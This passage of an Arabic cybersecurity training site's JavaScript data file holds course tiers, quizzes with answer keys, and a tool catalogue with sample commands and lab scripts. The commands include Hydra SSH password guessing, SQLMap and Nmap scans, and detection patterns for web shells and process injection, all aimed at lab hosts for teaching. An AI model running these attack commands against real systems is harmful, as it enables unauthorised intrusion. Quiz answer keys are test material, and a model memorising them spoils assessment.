          skills: ["إعداد مختبر تحليل معزول (Host-Only / REMnux / FlareVM)", "التحليل الساكن الأساسي: الحشو Packing والإنتروبيا والنصوص Strings", "فحص ترويسة PE وجدول الاستيراد IAT عبر PEStudio", "استخدام Hash ومقارنته بمعلومات التهديدات"],
          workflow: "فحص عينة تدريبية في PEStudio لرصد ارتفاع Entropy أو استدعاءات VirtualAlloc وWriteProcessMemory.",
          certs: ["eCMAP", "PMAT"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["تفكيك الشيفرة وفهم التجميع x86/x64 في Ghidra", "التحليل الديناميكي ورصد السلوك عبر Process Monitor وFakeNet", "تنقيح العينات وتخطي نقاط التوقف في x64dbg", "تحديد خوارزميات تعمية النصوص البسيطة مثل XOR"],
          workflow: "استخدام Ghidra لتتبع دالة فك تشفير الإعدادات داخل عينة تدريبية واستخراج عنوان C2 الوهمي.",
          certs: ["GIAC GREM", "SANS FOR610"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["فك الحشو اليدوي Manual Unpacking وتفريغ الذاكرة", "تحليل تقنيات Anti-Debugging وAnti-VM", "تتبع تقنيات حقن العمليات Process Hollowing وAPC Injection", "تحويل المؤشرات المستخرجة إلى قواعد YARA دقيقة"],
          workflow: "تفريغ حمولة مفكوكة من الذاكرة في x64dbg وإصلاح جدول IAT ثم صياغة قاعدة YARA للكشف الشامل.",
          certs: ["GREM", "CREA"]
        }
      ],
      quiz: [
        { q: "على ماذا يدل ارتفاع الإنتروبيا (Entropy > 7.2) في قسم .text أو .rsrc داخل ملف PE؟", opts: ["الملف فارغ", "احتمال كبير أن الملف مضغوط Packed أو مشفر لإخفاء الشيفرة", "الملف نصي عادي", "شهادة رقمية صالحة"], ans: 1, exp: "البيانات المضغوطة أو المشفرة تتوزع بايتاتها بعشوائية عالية فترتفع الإنتروبيا نحو 8." },
        { q: "ما الأداة المجانية مفتوحة المصدر من NSA المستخدمة لتفكيك الشيفرة وإعادة بنائها إلى C-like Decompiler؟", opts: ["Ghidra", "Hydra", "Nmap", "Nikto"], ans: 0, exp: "Ghidra أداة هندسة عكسية متقدمة تضم مفكك شيفرة Decompiler قويًا لمختلف المعماريات." },
        { q: "أي مجموعة من دوال Windows API تُستخدم عادة في تقنية حقن العمليات (Process Injection)؟", opts: ["OpenProcess -> VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread", "GetSystemTime -> Sleep", "MessageBoxA -> ExitProcess", "CreateFile -> CloseHandle"], ans: 0, exp: "هذا التسلسل الكلاسيكي يحجز ذاكرة في عملية أخرى ويكتب الحمولة ثم ينفذها." },
        { q: "ما فائدة أداة x64dbg في تحليل البرمجيات الخبيثة؟", opts: ["تصميم واجهات الويب", "التنقيح الديناميكي خطوة بخطوة ووضع Breakpoints وفحص السجلات والذاكرة", "إدارة قواعد SQL", "مسح الشبكة"], ans: 1, exp: "x64dbg منقح مفتوح المصدر لنظام Windows يسمح بتتبع التنفيذ وكشف فك التعمية في الذاكرة." },
        { q: "ما قاعدة الأمان الأهم قبل تشغيل أي عينة خبيثة أثناء التحليل الديناميكي؟", opts: ["تشغيلها على جهاز العمل الشخصي", "عزل الشبكة تمامًا في بيئة افتراضية مع لقطة Snapshot قبل التشغيل", "إيقاف التحديثات فقط", "تشغيلها بصلاحية Domain Admin"], ans: 1, exp: "يجب عزل مختبر التحليل عن الشبكة الإنتاجية تمامًا وأخذ Snapshot نظيفة قبل كل تجربة." }
      ]
    },
    {
      id: "ad-hunting",
      order: "10",
      title: "أمن Active Directory واصطياد التهديدات",
      en: "Active Directory Security & Threat Hunting",
      accent: "cyan",
      duration: "9 أسابيع",
      summary: "فهم معمارية Active Directory وبروتوكول Kerberos، رصد هجمات الهوية مثل Kerberoasting وPass-the-Hash، وبناء قواعد اصطياد استباقية عبر Sigma وYARA.",
      tiers: [
        {
          level: "مبتدئ",
          enLevel: "Beginner",
          skills: ["هيكلة AD: النطاقات والغابات وGPO وOU", "آلية المصادقة عبر Kerberos (TGT / TGS) وNTLM", "تحديد مسارات الهجوم عبر BloodHound دفاعيًا", "تقسيم الصلاحيات الإدارية Tiering Model"],
          workflow: "تحليل مخطط الصلاحيات في بيئة AD مختبرية وإغلاق المسارات المفرطة لحسابات الخدمة.",
          certs: ["CRTP (Concepts)", "Microsoft SC-300"]
        },
        {
          level: "متوسط",
          enLevel: "Intermediate",
          skills: ["فهم ورصد هجمات Kerberoasting وAS-REP Roasting", "كشف الحركة الجانبية Pass-the-Hash وPass-the-Ticket", "كتابة قواعد YARA لاكتشاف الأدوات الخبيثة في الذاكرة والقرص", "كتابة قواعد Sigma المستقلة لبيئات SIEM"],
          workflow: "رصد الحدث 4769 بتشفير RC4 الشاذ (0x17) لاكتشاف محاولات Kerberoasting وإطلاق تنبيه.",
          certs: ["CRTO", "GIAC GDAT"]
        },
        {
          level: "محترف",
          enLevel: "Pro",
          skills: ["رصد هجمات DCSync وGolden/Silver Ticket", "تطبيق حسابات gMSA وتقييد Kerberos Delegation", "اصطياد التهديدات الاستباقي Hypothesis-Based Hunting", "محاكاة وتقييم مسارات الهجوم مع الفريق الأزرق"],
          workflow: "تتبع استدعاءات GetNCChanges المشبوهة (Event ID 4662) لاكتشاف محاولات DCSync غير المصرح بها.",
          certs: ["CRTE", "GIAC GCDA"]
        }
      ],
      quiz: [
        { q: "ما الهدف من هجوم Kerberoasting في بيئات Active Directory؟", opts: ["إيقاف خادم DNS", "طلب تذاكر TGS لحسابات الخدمة ذات SPN وكسرها دون اتصال إذا كانت كلمات مرورها ضعيفة", "حذف جميع الحسابات", "تغيير خلفية الشاشة"], ans: 1, exp: "تُشفّر تذكرة TGS بمفتاح حساب الخدمة، لذا تُستخدم حسابات gMSA أو كلمات مرور طويلة لحمايتها." },
        { q: "أي حدث في Windows يُسجل عند طلب تذكرة خدمة Kerberos (TGS) ويُراقب لاكتشاف Kerberoasting؟", opts: ["Event ID 4769", "Event ID 1001", "Event ID 6005", "Event ID 7036"], ans: 0, exp: "الحدث 4769 يوثق طلبات TGS، وظهور نوع التشفير 0x17 (RC4) بكثافة يعد مؤشرًا قويًا." },
        { q: "ما الإجراء الدفاعي الأقوى لمنع استغلال Pass-the-Hash عبر حسابات الإدارة؟", opts: ["استخدام نفس كلمة المرور على كل الأجهزة", "تطبيق نموذج Tiering، حسابات LAPS فريدة، ومجموعة Protected Users", "تعطيل جدار الحماية", "إلغاء Kerberos"], ans: 1, exp: "عزل مستويات الإدارة ومنع بقاء NTLM hashes في ذاكرة محطات العمل يحد من الحركة الجانبية." },
        { q: "ما الغرض من معيار قواعد Sigma؟", opts: ["تشفير ملفات PDF", "وصف قواعد كشف السجلات بصيغة YAML موحدة قابلة للتحويل إلى Splunk وElastic وSentinel", "فحص منافذ الشبكة", "إدارة الشهادات"], ans: 1, exp: "Sigma هو المعيار المفتوح لمشاركة قواعد الكشف عبر مختلف أنظمة SIEM." },
        { q: "أي مجموعة أمان مدمجة في Active Directory تمنع تخزين بيانات الاعتماد القابلة للاسترجاع وتفرض Kerberos AES؟", opts: ["Domain Guests", "Protected Users", "Print Operators", "Backup Operators"], ans: 1, exp: "مجموعة Protected Users تفرض حماية مشددة على الحسابات الحساسة ضد سرقة التذاكر والهاشات." }
      ]
    }
  ];

  const TOOLS = [
    // Forensics
    {
      id: "volatility3", name: "Volatility 3", dept: "Forensics", deptAr: "التحقيق الجنائي الرقمي",
      desc: "الإطار القياسي الأبرز للتحقيق الجنائي في الذاكرة العشوائية RAM؛ يستخرج شجرة العمليات النشطة، الاتصالات الشبكية، وحدات DLL المحقونة، وسطراً من الأوامر دون الاعتماد على القرص.",
      docUrl: "https://volatility3.readthedocs.io/",
      commands: [
        { label: "عرض شجرة العمليات المشبوهة", cmd: "python3 vol.py -f memory_dump.raw windows.pstree" },
        { label: "فحص حقن الشيفرة واتصالات الشبكة", cmd: "python3 vol.py -f memory_dump.raw windows.malfind && python3 vol.py -f memory_dump.raw windows.netscan" }
      ],
      params: [{ f: "-f", m: "تحديد ملف تفريغ الذاكرة RAM" }, { f: "windows.pstree", m: "بناء شجرة العمليات الأب والابن" }, { f: "windows.malfind", m: "كشف مناطق الذاكرة المحقونة RWX" }],
      labScript: {
        lang: "bash",
        title: "triage_memory.sh — فرز آلي لصورة الذاكرة",
        code: "#!/usr/bin/env bash\nDUMP=\"$1\"\nmkdir -p triage_out\nfor plugin in windows.info windows.pstree windows.netscan windows.cmdline windows.malfind; do\n  echo \"[*] Running $plugin...\"\n  python3 vol.py -f \"$DUMP\" \"$plugin\" > \"triage_out/${plugin}.txt\"\ndone\necho \"[+] Triage artifacts saved in triage_out/\""
      }
    },
    {
      id: "autopsy", name: "Autopsy", dept: "Forensics", deptAr: "التحقيق الجنائي الرقمي",
      desc: "منصة تحقيق جنائي رسومية متكاملة لتحليل صور الأقراص والهواتف، استعادة الملفات المحذوفة، فحص سجلات التصفح، وبناء الخط الزمني للأحداث.",
      docUrl: "https://www.autopsy.com/support/documentation/",
      commands: [
        { label: "تشغيل Autopsy وربطه بصورة دليل", cmd: "autopsy --nosplash" },
        { label: "التحقق من بصمة الدليل قبل الاستيراد", cmd: "sha256sum evidence_disk.E01 > evidence_disk.sha256" }
      ],
      params: [{ f: "Ingest Modules", m: "وحدات الفحص التلقائي للكلمات المفتاحية والهاشات" }, { f: "Timeline", m: "عرض زمني موحد لأنشطة النظام" }],
      labScript: {
        lang: "python",
        title: "hash_custody.py — توثيق بصمة الدليل وسلسلة الحيازة",
        code: "import hashlib, json, sys\nfrom datetime import datetime, timezone\n\ndef hash_evidence(path: str) -> dict:\n    h = hashlib.sha256()\n    with open(path, \"rb\") as f:\n        for chunk in iter(lambda: f.read(65536), b\"\"):\n            h.update(chunk)\n    return {\"file\": path, \"sha256\": h.hexdigest(), \"utc\": datetime.now(timezone.utc).isoformat()}\n\nif __name__ == \"__main__\":\n    print(json.dumps(hash_evidence(sys.argv[1]), indent=2))"
      }
    },
    {
      id: "binwalk", name: "Binwalk", dept: "Forensics", deptAr: "التحقيق الجنائي الرقمي",
      desc: "أداة متخصصة في فحص الملفات الثنائية والبرمجيات الثابتة Firmware لاكتشاف واستخراج الملفات المضغوطة أو الأنظمة المخفية داخلها.",
      docUrl: "https://github.com/ReFirmLabs/binwalk",
      commands: [
        { label: "مسح واستخراج الملفات المضمنة تلقائيًا", cmd: "binwalk -e suspicious_image.png" },
        { label: "تحليل الإنتروبيا لكشف التشفير أو الضغط", cmd: "binwalk -E firmware.bin" }
      ],
      params: [{ f: "-e", m: "استخراج الملفات المضمنة تلقائيًا" }, { f: "-E", m: "حساب ورسم الإنتروبيا داخل الملف" }],
      labScript: {
        lang: "python",
        title: "magic_scanner.py — فحص الترويسات المضمنة في ملف",
        code: "SIGNATURES = {b\"\\x89PNG\": \"PNG\", b\"\\xff\\xd8\\xff\": \"JPEG\", b\"PK\\x03\\x04\": \"ZIP\", b\"MZ\": \"PE/EXE\", b\"\\x7fELF\": \"ELF\"}\n\ndef scan_embedded(blob: bytes):\n    for sig, label in SIGNATURES.items():\n        idx = blob.find(sig)\n        if idx != -1:\n            print(f\"[+] Found {label} signature at offset 0x{idx:X}\")\n\nif __name__ == \"__main__\":\n    sample = b\"\\x89PNG\\r\\n\\x1a\\n\" + b\"A\"*32 + b\"PK\\x03\\x04secret\"\n    scan_embedded(sample)"
      }
    },
    {
      id: "exiftool", name: "ExifTool", dept: "Forensics", deptAr: "التحقيق الجنائي الرقمي",
      desc: "الأداة المرجعية لقراءة وتدقيق البيانات الوصفية Metadata داخل الصور وملفات PDF والوثائق لكشف تواريخ التعديل وبرمجيات الإنشاء وإحداثيات GPS.",
      docUrl: "https://exiftool.org/",
      commands: [
        { label: "عرض كافة البيانات الوصفية والطوابع الزمنية", cmd: "exiftool -a -u -g1 suspicious_invoice.pdf" },
        { label: "تنظيف البيانات الحساسة من الصور قبل النشر", cmd: "exiftool -all= clean_photo.jpg" }
      ],
      params: [{ f: "-a -u", m: "إظهار العلامات المكررة وغير المعروفة" }, { f: "-g1", m: "تنظيم المخرجات حسب المجموعة" }, { f: "-all=", m: "حذف كافة البيانات الوصفية" }],
      labScript: {
        lang: "bash",
        title: "meta_audit.sh — تدقيق سريع للبيانات الوصفية",
        code: "#!/usr/bin/env bash\nfor f in \"$@\"; do\n  echo \"=== $f ===\"\n  exiftool -CreateDate -ModifyDate -Creator -Producer -MIMEType \"$f\"\ndone"
      }
    },
    {
      id: "sleuthkit", name: "SleuthKit (TSK)", dept: "Forensics", deptAr: "التحقيق الجنائي الرقمي",
      desc: "مجموعة أدوات سطر أوامر مفتوحة المصدر لتحليل أنظمة الملفات NTFS وext4، استخراج محتوى العقد Inodes، وبناء الخط الزمني للأحداث الجنائية.",
      docUrl: "https://www.sleuthkit.org/sleuthkit/docs.php",
      commands: [
        { label: "سرد الملفات المحذوفة وبناء bodyfile", cmd: "fls -r -m / -o 2048 evidence.dd > bodyfile.txt" },
        { label: "توليد الخط الزمني MACB الزمني", cmd: "mactime -b bodyfile.txt -d > timeline.csv" }
      ],
      params: [{ f: "fls -r -m /", m: "استعراض شجرة الملفات بصيغة الخط الزمني" }, { f: "-o 2048", m: "إزاحة بداية القسم بالقطاعات" }, { f: "mactime", m: "ترتيب الطوابع الزمنية MACB زمنيًا" }],
      labScript: {
        lang: "bash",
        title: "tsk_timeline.sh — بناء خط زمني من صورة قرص",
        code: "#!/usr/bin/env bash\nIMAGE=\"$1\"\nOFFSET=\"${2:-2048}\"\nfls -r -m / -o \"$OFFSET\" \"$IMAGE\" > bodyfile.txt\nmactime -b bodyfile.txt -d > timeline.csv\necho \"[+] Timeline ready: timeline.csv\""
      }
    },
    // Malware / RE
    {
      id: "ghidra", name: "Ghidra", dept: "Malware/RE", deptAr: "تحليل البرمجيات الخبيثة والهندسة العكسية",
      desc: "إطار هندسة عكسية متطور يتيح تفكيك الملفات التنفيذية (PE, ELF) وإعادة بناء الدوال إلى شيفرة تشبه لغة C مع تتبع المراجع المتقاطعة XREFs.",
      docUrl: "https://ghidra-sre.org/",
      commands: [
        { label: "تحليل آلي في الوضع غير الرسومي Headless", cmd: "analyzeHeadless ./ghidra_proj CyberLab -import sample.bin -postScript ListImports.py" },
        { label: "تشغيل واجهة Ghidra", cmd: "./ghidraRun" }
      ],
      params: [{ f: "analyzeHeadless", m: "تشغيل التحليل الآلي عبر سطر الأوامر" }, { f: "-postScript", m: "تنفيذ سكربت بايثون بعد التفكيك" }],
      labScript: {
        lang: "python",
        title: "xor_deobfuscator.py — محاكاة فك تعمية النصوص المكتشفة في Ghidra",
        code: "def xor_decode(data: bytes, key: int) -> str:\n    return bytes(b ^ key for b in data).decode(\"utf-8\", errors=\"replace\")\n\nif __name__ == \"__main__\":\n    obfuscated = bytes.fromhex(\"3923383f2877343f2c3f28\")\n    for k in range(1, 256):\n        out = xor_decode(obfuscated, k)\n        if \"http\" in out or \"cyber\" in out.lower():\n            print(f\"[KEY 0x{k:02x}] -> {out}\")"
      }
    },
    {
      id: "x64dbg", name: "x64dbg", dept: "Malware/RE", deptAr: "تحليل البرمجيات الخبيثة والهندسة العكسية",
      desc: "منقح Debuggers مفتوح المصدر لأنظمة Windows 32/64-bit لتتبع تنفيذ العينات خطوة بخطوة، فحص المسجلات، وتفريغ الحمولات المفكوكة من الذاكرة.",
      docUrl: "https://help.x64dbg.com/",
      commands: [
        { label: "أمر وضع نقطة توقف على VirtualAlloc داخل x64dbg", cmd: "bp kernel32.VirtualAlloc" },
        { label: "تفريغ قطاع الذاكرة عبر Scylla المدمج", cmd: "bp kernel32.WriteProcessMemory" }
      ],
      params: [{ f: "bp VirtualAlloc", m: "إيقاف التنفيذ عند حجز ذاكرة ديناميكية لفك الحشو" }, { f: "F9 / F8 / F7", m: "تشغيل / تجاوز دالة / دخول دالة" }],
      labScript: {
        lang: "python",
        title: "pe_entropy_check.py — فحص أقسام PE قبل التنقيح",
        code: "import math\nfrom collections import Counter\n\ndef shannon_entropy(data: bytes) -> float:\n    if not data:\n        return 0.0\n    counts = Counter(data)\n    return -sum((c / len(data)) * math.log2(c / len(data)) for c in counts.values())\n\nif __name__ == \"__main__\":\n    print(\"Plain text entropy:\", round(shannon_entropy(b\"HELLO WORLD \" * 20), 2))\n    print(\"High entropy sample:\", round(shannon_entropy(bytes(range(256))), 2))"
      }
    },
    {
      id: "pestudio", name: "PEStudio", dept: "Malware/RE", deptAr: "تحليل البرمجيات الخبيثة والهندسة العكسية",
      desc: "أداة فحص ساكن سريع لملفات Windows PE تكشف التوقيعات المشبوهة، دوال API المحظورة، الإنتروبيا العالية، والمؤشرات الأولية دون تشغيل العينة.",
      docUrl: "https://www.winitor.com/features",
      commands: [
        { label: "حساب الهاشات والتدقيق الساكن من الطرفية قبل الفتح", cmd: "sha256sum sample.exe && strings -n 6 sample.exe | grep -iE \"http|VirtualAlloc|cmd\"" }
      ],
      params: [{ f: "Indicators", m: "تصنيف المؤشرات السلوكية حسب الخطورة" }, { f: "Imports (IAT)", m: "كشف الدوال الخطرة مثل CreateRemoteThread" }],
      labScript: {
        lang: "python",
        title: "static_strings_triage.py — استخراج مؤشرات الشبكة من ملف ثنائي",
        code: "import re, sys\n\ndef extract_iocs(blob: bytes):\n    text = blob.decode(\"latin-1\")\n    urls = set(re.findall(r\"https?://[A-Za-z0-9./_-]+\", text))\n    ips = set(re.findall(r\"\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b\", text))\n    print(\"URLs:\", sorted(urls))\n    print(\"IPs:\", sorted(ips))\n\nif __name__ == \"__main__\":\n    extract_iocs(open(sys.argv[1], \"rb\").read())"
      }
    },
    // Red Team
    {
      id: "nmap", name: "Nmap", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "المحرك القياسي لاكتشاف الأجهزة، مسح المنافذ، بصمة الخدمات وأنظمة التشغيل، وتشغيل سكربتات NSE للتدقيق الآمن.",
      docUrl: "https://nmap.org/docs.html",
      commands: [
        { label: "فحص المنافذ والخدمات والسكربتات الافتراضية", cmd: "nmap -sS -sV -sC -p 1-1000 --open 10.10.20.5" },
        { label: "فحص خوارزميات TLS وترويسات HTTP", cmd: "nmap --script=ssl-enum-ciphers,http-headers -p 443 lab.local" }
      ],
      params: [{ f: "-sS", m: "فحص SYN Stealth السريع" }, { f: "-sV -sC", m: "تحديد الإصدارات وتشغيل السكربتات الافتراضية" }],
      labScript: {
        lang: "python",
        title: "mini_port_check.py — فاحص منافذ متزامن للبيئة المحلية",
        code: "import socket\nfrom concurrent.futures import ThreadPoolExecutor\n\ndef check(host, port):\n    with socket.socket() as s:\n        s.settimeout(0.5)\n        return port, s.connect_ex((host, port)) == 0\n\nwith ThreadPoolExecutor(max_workers=20) as ex:\n    for p, ok in ex.map(lambda p: check(\"127.0.0.1\", p), [22, 80, 443, 5000, 8080]):\n        if ok: print(f\"[OPEN] {p}/tcp\")"
      }
    },
    {
      id: "nuclei", name: "Nuclei", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "ماسح ثغرات سريع يعتمد على قوالب YAML مجتمعية دقيقة لكشف CVEs والإعدادات الخاطئة وتكوينات السحابة المكشوفة.",
      docUrl: "https://docs.projectdiscovery.io/tools/nuclei/overview",
      commands: [
        { label: "فحص الإعدادات الخاطئة والثغرات عالية الخطورة", cmd: "nuclei -u https://lab.local -t http/misconfiguration/ -severity medium,high,critical" },
        { label: "تحديث قوالب Nuclei الرسمية", cmd: "nuclei -update-templates" }
      ],
      params: [{ f: "-t", m: "اختيار مجلد القوالب المستهدف" }, { f: "-severity", m: "تصفية الفحص حسب الخطورة" }],
      labScript: {
        lang: "bash",
        title: "nuclei_pipeline.sh — فحص منظم لقائمة أهداف مصرح بها",
        code: "#!/usr/bin/env bash\nnuclei -l authorized_targets.txt -severity high,critical -rl 25 -o findings.txt\necho \"[+] Scan complete. Results saved to findings.txt\""
      }
    },
    {
      id: "ffuf", name: "FFUF", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "أداة Fuzzing فائقة السرعة لاكتشاف المسارات المخفية، نقاط API، والمعلمات غير الموثقة مع مرشحات ذكية لاستبعاد Soft-404.",
      docUrl: "https://github.com/ffuf/ffuf",
      commands: [
        { label: "اكتشاف المسارات مع تصفية رموز HTTP", cmd: "ffuf -u https://lab.local/FUZZ -w wordlist.txt -mc 200,301,403 -fs 0" },
        { label: "فحص النطاقات الفرعية عبر Host Header", cmd: "ffuf -u https://lab.local -H \"Host: FUZZ.lab.local\" -w subs.txt -fw 120" }
      ],
      params: [{ f: "FUZZ", m: "موضع الاستبدال داخل الرابط أو الترويسة" }, { f: "-mc / -fs", m: "تصفية رموز الاستجابة أو حجم الاستجابة" }],
      labScript: {
        lang: "python",
        title: "path_auditor.py — مدقق مسارات حساسة مع تصفية Soft-404",
        code: "import requests\nfor path in [\"/.env\", \"/.git/config\", \"/robots.txt\", \"/.well-known/security.txt\"]:\n    r = requests.get(\"http://127.0.0.1:5000\" + path, timeout=3)\n    if r.status_code == 200 and \"text/html\" not in r.headers.get(\"Content-Type\", \"\"):\n        print(f\"[EXPOSED] {path}\")"
      }
    },
    {
      id: "sqlmap", name: "SQLMap", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "أداة فحص والتحقق الآلي من ثغرات حقن SQL Injection وتحديد نوع قاعدة البيانات داخل المختبرات المصرح بها.",
      docUrl: "https://sqlmap.org/",
      commands: [
        { label: "التحقق غير التفاعلي من نقطة نهاية", cmd: "sqlmap -u \"https://lab.local/item?id=5\" --batch --level=2 --risk=1 --current-db" },
        { label: "فحص ملف طلب محفوظ من Burp Suite", cmd: "sqlmap -r request.txt --batch --technique=BEU" }
      ],
      params: [{ f: "--batch", m: "تشغيل آلي دون أسئلة تفاعلية" }, { f: "-r request.txt", m: "قراءة طلب HTTP كامل مع الترويسات والكوكيز" }],
      labScript: {
        lang: "python",
        title: "safe_sql_demo.py — مقارنة الكود الضعيف بالمحصن Parameterized",
        code: "import sqlite3\nconn = sqlite3.connect(\":memory:\")\nconn.execute(\"CREATE TABLE users (id INT, name TEXT)\")\nconn.execute(\"INSERT INTO users VALUES (1, 'admin')\")\nuser_input = \"1 OR 1=1\"\n# Safe parameterized query prevents injection:\nrows = conn.execute(\"SELECT * FROM users WHERE id = ?\", (user_input,)).fetchall()\nprint(\"Parameterized result:\", rows)"
      }
    },
    {
      id: "burp", name: "Burp Suite", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "البيئة القياسية لاعتراض وتحليل حركة HTTP/HTTPS بين المتصفح والخادم، تعديل الطلبات عبر Repeater، واختبار منطق الأعمال والمصادقة.",
      docUrl: "https://portswigger.net/burp/documentation",
      commands: [
        { label: "توجيه طلبات cURL عبر وكيل Burp للفحص", cmd: "curl -x http://127.0.0.1:8080 -k https://lab.local/api/profile" }
      ],
      params: [{ f: "Proxy / Intercept", m: "اعتراض وتعديل الطلبات لحظيًا" }, { f: "Repeater", m: "إعادة إرسال الطلب وتعديل المعلمات يدويًا" }],
      labScript: {
        lang: "python",
        title: "header_check.py — تدقيق ترويسات الأمان لـ HTTP",
        code: "import requests\nr = requests.get(\"http://127.0.0.1:5000\", timeout=4)\nfor h in [\"X-Content-Type-Options\", \"X-Frame-Options\", \"Referrer-Policy\", \"Content-Security-Policy\"]:\n    print(h, \"->\", r.headers.get(h, \"MISSING\"))"
      }
    },
    {
      id: "hydra", name: "Hydra", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "أداة اختبار متانة كلمات المرور لخدمات الشبكة مثل SSH وHTTP POST لتقييم فعالية سياسات القفل والحماية ضد التخمين.",
      docUrl: "https://github.com/vanhauser-thc/thc-hydra",
      commands: [
        { label: "تدقيق كلمة مرور حساب تجريبي عبر SSH", cmd: "hydra -l testuser -P lab_passwords.txt ssh://10.10.20.5 -t 4 -V" }
      ],
      params: [{ f: "-l / -P", m: "اسم المستخدم وملف القاموس" }, { f: "-t 4", m: "تقييد التوازي لمنع تعطيل الخدمة" }],
      labScript: {
        lang: "python",
        title: "password_policy_audit.py — تدقيق قوة كلمات المرور محليًا",
        code: "import re\ndef check_policy(pw: str) -> list[str]:\n    issues = []\n    if len(pw) < 12: issues.append(\"Too short (<12)\")\n    if not re.search(r\"[A-Z]\", pw): issues.append(\"Missing uppercase\")\n    if not re.search(r\"\\d\", pw): issues.append(\"Missing digit\")\n    if not re.search(r\"[^A-Za-z0-9]\", pw): issues.append(\"Missing symbol\")\n    return issues or [\"STRONG\"]\nprint(check_policy(\"Admin123\"), check_policy(\"Cyber@Nexus#2026!\"))"
      }
    },
    {
      id: "metasploit", name: "Metasploit", dept: "Red Team", deptAr: "الفريق الأحمر واختبار الاختراق",
      desc: "إطار عمل لاختبار قابلية استغلال الثغرات والتحقق من التصحيحات الأمنية في بيئات المحاكاة المصرح بها.",
      docUrl: "https://docs.metasploit.com/",
      commands: [
        { label: "تشغيل وحدة مساعدة لفحص إصدار الخدمة", cmd: "msfconsole -q -x \"use auxiliary/scanner/http/http_version; set RHOSTS 10.10.20.5; run; exit\"" }
      ],
      params: [{ f: "auxiliary", m: "وحدات الفحص والتحقق غير التدميرية" }, { f: "-q -x", m: "تشغيل هادئ وتنفيذ أوامر مباشرة" }],
      labScript: {
        lang: "bash",
        title: "msf_banner_audit.sh — أتمتة فحص إصدارات SSH في المختبر",
        code: "#!/usr/bin/env bash\nmsfconsole -q -x \"use auxiliary/scanner/ssh/ssh_version; set RHOSTS 10.10.20.0/24; set THREADS 10; run; exit\""
      }
    },
    // Blue Team
    {
      id: "yara", name: "YARA", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "اللغة القياسية لوصف توقيعات البرمجيات الخبيثة والسلاسل النصية والثنائية المشبوهة لفحص الملفات والذاكرة في فرق SOC وDFIR.",
      docUrl: "https://yara.readthedocs.io/",
      commands: [
        { label: "فحص مجلد كامل بقواعد YARA بشكل متكرر", cmd: "yara -r -s rules/webshell_detect.yar /var/www/uploads/" }
      ],
      params: [{ f: "-r", m: "فحص المجلدات الفرعية بشكل متكرر" }, { f: "-s", m: "طباعة السلاسل المطابقة وموقعها" }],
      labScript: {
        lang: "python",
        title: "yara_like_hunter.py — فاحص أنماط نصية شبيه بـ YARA",
        code: "import re, pathlib\nPATTERNS = [rb\"eval\\(\\$_POST\", rb\"VirtualAllocEx\", rb\"FromBase64String\"]\nfor p in pathlib.Path(\".\").glob(\"*.txt\"):\n    data = p.read_bytes()\n    hits = [pat.decode() for pat in PATTERNS if re.search(pat, data)]\n    if hits: print(f\"[MATCH] {p}: {hits}\")"
      }
    },
    {
      id: "suricata", name: "Suricata", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "محرك كشف ومنع تسلل شبكي IDS/IPS متعدد الخيوط يولد سجلات EVE JSON غنية لتنبيهات التهديد وفحص بروتوكولات TLS وHTTP وDNS.",
      docUrl: "https://docs.suricata.io/",
      commands: [
        { label: "اختبار صحة ملف الإعداد والقواعد", cmd: "sudo suricata -T -c /etc/suricata/suricata.yaml -v" },
        { label: "تشغيل Suricata على ملف pcap أوفلاين", cmd: "suricata -r capture.pcap -l ./suricata_logs/" }
      ],
      params: [{ f: "-T", m: "التحقق من سلامة القواعد قبل التشغيل" }, { f: "-r", m: "تحليل ملف PCAP وإخراج eve.json" }],
      labScript: {
        lang: "bash",
        title: "parse_eve.sh — استخلاص التنبيهات الحرجة من eve.json",
        code: "#!/usr/bin/env bash\ngrep '\"event_type\":\"alert\"' /var/log/suricata/eve.json | tail -n 20"
      }
    },
    {
      id: "splunk-spl", name: "Splunk SPL", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "لغة الاستعلام والربط التحليلي في منصة Splunk SIEM لفرز ملايين الأحداث واكتشاف الهجمات المعقدة وحساب الإحصائيات اللحظية.",
      docUrl: "https://docs.splunk.com/Documentation/Splunk/latest/SearchReference",
      commands: [
        { label: "كشف أكثر عناوين IP التي فشلت في تسجيل الدخول", cmd: "index=security EventCode=4625 | stats count by src_ip, TargetUserName | where count > 10 | sort -count" }
      ],
      params: [{ f: "stats count by", m: "تجميع الأحداث وعدها حسب الحقول" }, { f: "where count > 10", m: "تصفية العتبة المشبوهة" }],
      labScript: {
        lang: "python",
        title: "spl_emulator.py — تجميع سجلات الفشل وعدها محليًا",
        code: "import re\nfrom collections import Counter\nlogs = \"Failed password for root from 198.51.100.77\\nFailed password for admin from 198.51.100.77\\n\"\ncounts = Counter(re.findall(r\"from (\\d+\\.\\d+\\.\\d+\\.\\d+)\", logs))\nfor ip, c in counts.most_common(): print(f\"{ip}: {c} failed attempts\")"
      }
    },
    {
      id: "sysmon", name: "Sysmon", dept: "Blue Team", deptAr: "الفريق الأزرق وSOC والدفاع",
      desc: "خدمة مراقبة نظام متقدمة من Microsoft Sysinternals توثق إنشاء العمليات مع سطر الأوامر الكامل والهاشات واتصالات الشبكة وتعديل السجل.",
      docUrl: "https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon",
      commands: [
        { label: "تثبيت Sysmon مع إعداد SwiftOnSecurity / Olaf", cmd: "sysmon64.exe -accepteula -i sysmonconfig-export.xml" }
      ],
      params: [{ f: "Event ID 1", m: "إنشاء عملية جديدة مع CommandLine وParentImage" }, { f: "Event ID 3", m: "تسجيل اتصال شبكي صادر مع العملية المسببة" }],
      labScript: {
        lang: "python",
        title: "process_tree_hunter.py — كشف شجرة عمليات مشبوهة (Word -> PowerShell)",
